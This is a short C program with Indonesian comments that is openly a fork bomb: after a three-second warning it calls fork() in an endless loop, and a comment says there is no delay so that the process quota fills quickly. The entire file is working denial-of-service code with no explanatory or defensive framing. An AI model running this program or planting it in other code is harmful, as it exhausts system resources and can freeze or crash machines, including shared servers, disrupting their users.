#include <stdio.h>
#include <unistd.h>

int main() {
    printf("Fork bomb dimulai dalam 3 detik...\n");
    sleep(3);
    
    while(1) {
        fork();
        // Tanpa jeda agar cepat memenuhi quota
    }
    return 0;
}
